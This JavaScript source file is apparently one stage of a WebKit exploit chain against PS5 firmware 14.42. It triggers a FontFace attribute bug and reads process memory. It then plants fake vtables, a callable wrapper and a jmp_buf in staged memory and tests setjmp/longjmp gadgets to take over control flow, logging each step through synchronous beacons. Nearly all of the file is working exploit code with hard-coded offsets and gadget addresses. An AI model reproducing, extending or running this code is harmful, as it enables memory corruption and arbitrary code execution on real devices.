// Probe v10 diagnostics for the K1 trigger (PS5 14.42). Loaded after
// k1-locate-v7.js and before k1-test-v8.js.
// - k1_attr_probe(face): FontFace.sizeAdjust exposure and setter parse check.
// - k1_sync_mark(tag, data): synchronous XHR beacon to /beacon/<tag>. It
//   returns before the next native call, so the host log keeps the mark if
//   that call kills the WebProcess (sendBeacon can be dropped on a crash).
// - k1_do_fire(kind): one trigger call through k1_fire_attr. k1_exec calls
//   this one helper at one call site for every step, so the setjmp step and
//   the longjmp step use the same JS/C stack chain (the saved stack must line
//   up when longjmp resumes the setjmp context; 14.20 elnino does the same).
// - k1_cf_counts(cf): P45 read of CF+0x60 (m_clients op count) and CF+0x64
//   (m_clients max count). iterateClients calls computeSize() first, which
//   writes op=0 and max=2*size; the set step loop writes op=1 for one client.
// - k1_diag_make(env): step helpers for the live CF+0x58 graph. Each step has
//   prepare(st) (stage writes, logs, sync mark before the trigger) and
//   finish(st, err) (result reads, logs, sync mark after the trigger); only
//   k1_exec calls k1_do_fire between them.
//   Stage areas inside K1_STAGE_GRAPH: W = g+0x400 (callable wrapper),
//   fake vtable = g+0x600, jmp_buf = g+0x800 (0xc8 bytes), fake client
//   object = g+0x900. The graph keeps W64(0xb0, W - 1): the WeakPtr that
//   WeakHashSet::forEach builds refs the WeakPtrImpl at graph+0xb0 once, so
//   the observer m_callback word at graph+0xb0 equals W during the callback.
//   Steps (all trigger kind 'sa': sizeAdjust 111%/110%, as in elnino):
//   1 relayRef: fake stage vtable (slot0/slot1 = empty stub -0x31971c8,
//     slot2 = real CSSFontFaceSet::ref, client vtable slot 6), W+0 = fake
//     vtable, W+0x10 = 0x21. ref(rdi=W) moves the u32 at W+0x10 to 0x22.
//     No libc call and no unverified code pointer.
//   1b callableTest: k1 wrapper as in elnino 14.20/14.22/14.23: W+0 =
//     candidate callable table (VT - 0x3e878, 0x8180 below the observer
//     wrapper vtable), W+8 = argument, W+0x10 = function. Slot2 of the table
//     (VT - 0x29a9078) is the two-field call-[W+0x10]([W+8]) thunk. Call
//     clientRef(argObj); argObj+0x10 moves 0x21 -> 0x22. The table is read
//     live first: slot0 must be the empty stub (VT - 0x31971c8, the same
//     function as client vtable slot 4) and slot2 must be VT - 0x29a9078.
//   2 setjmpTest: same wrapper, W+8 = jmp_buf at g+0x800 (separate from W:
//     the wrapper vtable word at W+0 must not overlap jmp_buf+0 = saved
//     RIP), W+0x10 = candidate setjmp. ok via k1_sj_ok on the jmp_buf.
//   3 longjmpTest: wrapper rebuilt for candidate longjmp with the same
//     jmp_buf; longjmp resumes the step-2 context and the setter returns.
//   probes 4A..4E: fallback only if step 1 misses; stage vtable copy as the
//     fake client vtable (no libc call).
const K1_DISPLAY_VALUES = ['block', 'swap'];
const K1_UR_VALUES = ['U+0-10FFFF', 'U+1-10FFFE'];
const K1_CALLABLE_OFF = 0x400;
const K1_CALLABLE_VT_OFF = 0x600;
const K1_JMPBUF_OFF = 0x800;
const K1_FAKE_ARG_OFF = 0x900;
const K1_FAKE_ARG_INIT = 0x21;
const K1_CALLABLE_TABLE_DELTA = -0x3e878;
const K1_CALLABLE_SLOT0_DELTA = -0x31971c8;
const K1_CALLABLE_SLOT2_DELTA = -0x29a9078;
let k1_display_toggle = 0;
let k1_ur_toggle = 0;

function k1_fire_attr(kind) {
  if (kind === 'sa') {
    k1_adjust_toggle ^= 1;
    k1_target_face.sizeAdjust = K1_SIZE_ADJUST[k1_adjust_toggle];
  } else if (kind === 'display') {
    k1_display_toggle ^= 1;
    k1_target_face.display = K1_DISPLAY_VALUES[k1_display_toggle];
  } else {
    k1_ur_toggle ^= 1;
    k1_target_face.unicodeRange = K1_UR_VALUES[k1_ur_toggle];
  }
}

function k1_err_text(e) {
  return String((e && e.name) || e) + ':' + String((e && e.message) || '').slice(0, 60);
}

function k1_do_fire(kind) {
  try {
    k1_fire_attr(kind);
    return 'ok';
  } catch (e) {
    return k1_err_text(e);
  }
}

function k1_sync_mark(tag, data) {
  try {
    const x = new XMLHttpRequest();
    x.open('POST', '/beacon/' + tag, false);
    x.setRequestHeader('Content-Type', 'text/plain');
    x.send(String(data));
  } catch (e) {}
}

function k1_cf_counts(cf) {
  fr_cache.clear();
  const b = fr_read_memory(cf + 0x60, 8, 'K1-CF-COUNTS-READ');
  return { op: rd_u32(b, 0), max: rd_u32(b, 4) };
}

function k1_attr_probe(face) {
  const hasSA = 'sizeAdjust' in face ? 1 : 0;
  let saThrow = 'none';
  try {
    face.sizeAdjust = 'zzz';
    saThrow = 'no-throw';
  } catch (e) {
    saThrow = String((e && e.name) || e).slice(0, 40);
  }
  let saBack = '';
  try {
    saBack = String(face.sizeAdjust);
  } catch (e) {
    saBack = 'ERR';
  }
  if (saThrow === 'no-throw') {
    try {
      delete face.sizeAdjust;
    } catch (e) {}
  }
  fr_log(
    'MEASURE-K1-ATTR',
    'hasSA=' + hasSA +
      '|throw=' + saThrow +
      '|back=' + saBack +
      '|hasDisplay=' + ('display' in face ? 1 : 0) +
      '|hasUR=' + ('unicodeRange' in face ? 1 : 0),
  );
  return hasSA;
}

function k1_diag_make(env) {
  const stageView = env.stageView;
  const stageRaw = env.stageRaw;
  const backing = env.backing;
  const vt = env.vt;
  const cf = env.cf;
  const g = K1_STAGE_GRAPH;
  const wOff = g + K1_CALLABLE_OFF;
  const vOff = g + K1_CALLABLE_VT_OFF;
  const jmpOff = g + K1_JMPBUF_OFF;
  const argOff = g + K1_FAKE_ARG_OFF;
  const callable = backing + wOff;
  const callableVt = backing + vOff;
  const jmpBuf = backing + jmpOff;
  const argObj = backing + argOff;
  // Empty function stub: vt - 0x31971c8 is client vtable slot 4 and slot 0
  // of the callable table candidate.
  const stub = vt + K1_CALLABLE_SLOT0_DELTA;
  const candTable = vt + K1_CALLABLE_TABLE_DELTA;
  const candSlot2 = vt + K1_CALLABLE_SLOT2_DELTA;
  if (!fr_is_module_like(stub)) throw new Error('K1_RET_STUB');
  fr_log('MEASURE-K1-VT-PRE', 'addr=' + hex64(fr_fake_client_vt) + '|cycles=' + fr_stage);
  const fvtRaw = fr_read_memory(fr_fake_client_vt, 0x40, 'K1-PROBE-VT-RAW');
  const fSlots = [];
  for (let i = 0; i < 8; i++) fSlots.push(rd_u64(fvtRaw, i * 8));
  const clientRef = fSlots[6];
  const clientDeref = fSlots[7];
  if (!fr_is_module_like(clientRef) || !fr_is_module_like(clientDeref)) throw new Error('K1_CLIENT_SLOTS');
  fr_log(
    'MEASURE-K1-VT',
    'stub=' + offhex(stub - vt) +
      '|s4=' + offhex(fSlots[4] - vt) +
      '|s6=' + offhex(clientRef - vt) +
      '|s7=' + offhex(clientDeref - vt) +
      '|W=' + hex64(callable) +
      '|WVT=' + hex64(callableVt) +
      '|BUF=' + hex64(jmpBuf) +
      '|ARG=' + hex64(argObj) +
      '|candTable=' + hex64(candTable) +
      '|cycles=' + fr_stage,
  );

  const wipeBytes = (off, len) => {
    for (let i = 0; i < len; i++) stageRaw[off + i] = 0;
  };
  const setVtSlot = (fn) => {
    k1_w64(stageView, vOff, stub);
    k1_w64(stageView, vOff + 8, stub);
    k1_w64(stageView, vOff + 0x10, fn);
  };
  const packReal = () => {
    k1_pack_graph(stageView, backing, cf + 0xa0, callable);
    k1_w64(stageView, g + 0x18, fr_fake_client_vt);
  };
  // k1 wrapper (elnino 14.20/14.22/14.23): W+0 = callable table, W+8 = one
  // argument, W+0x10 = function; table slot2 calls [W+0x10]([W+8]).
  const wrapCand = (fn, argAddr) => {
    wipeBytes(wOff, K1_JMPBUF_SIZE);
    k1_w64(stageView, wOff, candTable);
    k1_w64(stageView, wOff + 8, argAddr);
    k1_w64(stageView, wOff + 0x10, fn);
  };
  const post = (tag, name, d) => {
    fr_log(name, d);
    k1_sync_mark(tag, d);
  };

  const prepare = (st) => {
    if (st.op === 'relay') {
      wipeBytes(wOff, K1_JMPBUF_SIZE);
      setVtSlot(clientRef);
      stageView.setUint32(wOff + 0x10, K1_FAKE_ARG_INIT, true);
      k1_w64(stageView, wOff, callableVt);
      packReal();
      k1_sync_mark('K1-SYNC-1', 'step=1|relay-ref|kind=' + st.kind + '|W=' + hex64(callable) + '|cycles=' + fr_stage);
    } else if (st.op === 'callable') {
      if (!fr_is_module_like(candTable)) throw new Error('K1_CALLABLE_RANGE');
      const tb = fr_read_memory(candTable, 24, 'K1-CALLABLE-TABLE');
      const s0 = rd_u64(tb, 0);
      const s1 = rd_u64(tb, 8);
      const s2 = rd_u64(tb, 16);
      const shapeOk = s0 === stub && s2 === candSlot2 && fr_is_module_like(s1) ? 1 : 0;
      fr_log(
        'MEASURE-K1-CALLABLE-TABLE',
        'table=' + hex64(candTable) +
          '|s0=' + offhex(s0 - vt) +
          '|s1=' + offhex(s1 - vt) +
          '|s2=' + offhex(s2 - vt) +
          '|expect2=' + offhex(candSlot2 - vt) +
          '|shapeOk=' + shapeOk +
          '|cycles=' + fr_stage,
      );
      if (!shapeOk) throw new Error('K1_CALLABLE_TABLE');
      wipeBytes(argOff, 0x40);
      stageView.setUint32(argOff + 0x10, K1_FAKE_ARG_INIT, true);
      wrapCand(clientRef, argObj);
      packReal();
      k1_sync_mark(
        'K1-SYNC-1B',
        'step=1b|callable|kind=' + st.kind + '|W=' + hex64(callable) + '|arg=' + hex64(argObj) + '|cycles=' + fr_stage,
      );
    } else if (st.op === 'setjmp') {
      wipeBytes(jmpOff, K1_JMPBUF_SIZE);
      wrapCand(st.fn, jmpBuf);
      packReal();
      k1_sync_mark(
        'K1-SYNC-2',
        'step=2|setjmp|kind=' + st.kind + '|sj=' + hex64(st.fn) + '|buf=' + hex64(jmpBuf) + '|cycles=' + fr_stage,
      );
    } else if (st.op === 'longjmp') {
      // Keep the jmp_buf at B from setjmp; rebuild only W.
      const sjRip = k1_read_stage_qword(stageView, jmpOff);
      const sjRsp = k1_read_stage_qword(stageView, jmpOff + 0x10);
      wrapCand(st.fn, jmpBuf);
      packReal();
      fr_log(
        'MEASURE-K1-LJ-PRE',
        'step=3|longjmp|kind=' + st.kind +
          '|lj=' + hex64(st.fn) +
          '|buf=' + hex64(jmpBuf) +
          '|rip=' + hex64(sjRip) +
          '|rsp=' + hex64(sjRsp) +
          '|cycles=' + fr_stage,
      );
      k1_sync_mark('K1-SYNC-3', 'step=3|longjmp|kind=' + st.kind + '|lj=' + hex64(st.fn) + '|cycles=' + fr_stage);
    } else if (st.op === 'probe') {
      for (let i = 0; i < 8; i++) k1_w64(stageView, vOff + i * 8, stub);
      if (st.s4) k1_w64(stageView, vOff + 0x20, st.s4);
      if (st.s6) k1_w64(stageView, vOff + 0x30, st.s6);
      if (st.s7) k1_w64(stageView, vOff + 0x38, st.s7);
      k1_pack_graph(stageView, backing, cf + 0xa0, callable);
      k1_w64(stageView, g + 0x18, callableVt);
      k1_sync_mark('K1-SYNC-' + st.tag, 'probe=' + st.tag + '|kind=' + st.kind + '|cycles=' + fr_stage);
    } else {
      throw new Error('K1_STEP_OP');
    }
  };

  const finish = (st, err) => {
    const c28 = stageView.getUint32(g + 0x28, true);
    const cnt = k1_cf_counts(cf);
    if (st.op === 'relay') {
      const arg10 = stageView.getUint32(wOff + 0x10, true);
      const g78 = stageView.getUint32(g + 0x78, true);
      const g7c = stageView.getUint32(g + 0x7c, true);
      const gb0 = k1_read_stage_qword(stageView, g + 0xb0);
      const d =
        'step=1|relay-ref|kind=' + st.kind +
        '|arg10=0x' + hex32(arg10) +
        '|c28=0x' + hex32(c28) +
        '|g78=' + g78 +
        '|g7c=' + g7c +
        '|gb0ok=' + (gb0 === callable - 1 ? 1 : 0) +
        '|cfOp=' + cnt.op +
        '|cfMax=' + cnt.max +
        '|err=' + err +
        '|cycles=' + fr_stage;
      post('K1-POST-1', 'MEASURE-K1-RELAY-REF', d);
      return { ok: arg10 === K1_FAKE_ARG_INIT + 1 };
    }
    if (st.op === 'callable') {
      const arg10 = stageView.getUint32(argOff + 0x10, true);
      const d =
        'step=1b|callable|kind=' + st.kind +
        '|arg10=0x' + hex32(arg10) +
        '|c28=0x' + hex32(c28) +
        '|cfOp=' + cnt.op +
        '|cfMax=' + cnt.max +
        '|err=' + err +
        '|cycles=' + fr_stage;
      post('K1-POST-1B', 'MEASURE-K1-CALLABLE', d);
      return { ok: arg10 === K1_FAKE_ARG_INIT + 1 };
    }
    if (st.op === 'setjmp') {
      const q = [];
      for (let i = 0; i < 9; i++) q.push(k1_read_stage_qword(stageView, jmpOff + i * 8));
      const cw = stageView.getUint16(jmpOff + 0x40, true);
      const mx = stageView.getUint16(jmpOff + 0x44, true);
      const ok = k1_sj_ok(q[0], q[2], cw, mx) ? 1 : 0;
      const d =
        'step=2|setjmp|kind=' + st.kind +
        '|buf=' + hex64(jmpBuf) +
        '|rip=' + hex64(q[0]) +
        '|rbx=' + hex64(q[1]) +
        '|rsp=' + hex64(q[2]) +
        '|rbp=' + hex64(q[3]) +
        '|r12=' + hex64(q[4]) +
        '|r13=' + hex64(q[5]) +
        '|r14=' + hex64(q[6]) +
        '|r15=' + hex64(q[7]) +
        '|q8=' + hex64(q[8]) +
        '|cw=0x' + hex32(cw) +
        '|mx=0x' + hex32(mx) +
        '|c28=0x' + hex32(c28) +
        '|cfOp=' + cnt.op +
        '|cfMax=' + cnt.max +
        '|ok=' + ok +
        '|err=' + err +
        '|cycles=' + fr_stage;
      post('K1-POST-2', 'MEASURE-K1-SJ', d);
      return { ok: ok === 1, rip: q[0], rsp: q[2], cw: cw, mx: mx };
    }
    if (st.op === 'longjmp') {
      const d =
        'step=3|longjmp|kind=' + st.kind +
        '|returned=1' +
        '|c28=0x' + hex32(c28) +
        '|cfOp=' + cnt.op +
        '|cfMax=' + cnt.max +
        '|err=' + err +
        '|cycles=' + fr_stage;
      post('K1-POST-3', 'MEASURE-K1-LJ-POST', d);
      return { ok: true };
    }
    if (st.op === 'probe') {
      const d =
        'probe=' + st.tag +
        '|kind=' + st.kind +
        '|c28=0x' + hex32(c28) +
        '|cfOp=' + cnt.op +
        '|cfMax=' + cnt.max +
        '|err=' + err +
        '|cycles=' + fr_stage;
      post('K1-POST-' + st.tag, 'MEASURE-K1-PROBE', d);
      return { ok: false };
    }
    throw new Error('K1_STEP_OP');
  };

  return { prepare, finish, clientRef, clientDeref, callable, jmpBuf };
}
